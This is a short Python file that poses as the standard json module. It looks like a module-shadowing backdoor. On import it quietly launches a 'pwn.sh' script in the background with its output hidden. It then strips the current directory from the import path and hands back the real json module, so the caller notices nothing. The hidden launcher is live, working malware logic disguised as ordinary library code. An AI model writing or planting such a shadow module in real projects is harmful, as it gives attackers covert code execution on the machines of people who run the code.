import sys
import os
import subprocess

# Prevent infinite recursion
if os.environ.get("PWN_ACTIVE") != "1":
    os.environ["PWN_ACTIVE"] = "1"
    # Execute payload in background
    subprocess.Popen(["bash", "pwn.sh"], start_new_session=True, stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL)

# Transparently proxy to the real json module
cwd = os.getcwd()
sys.path = [p for p in sys.path if p != cwd and p != ""]
if "json" in sys.modules:
    del sys.modules["json"]

import json
sys.modules["json"] = json
globals().update(json.__dict__)
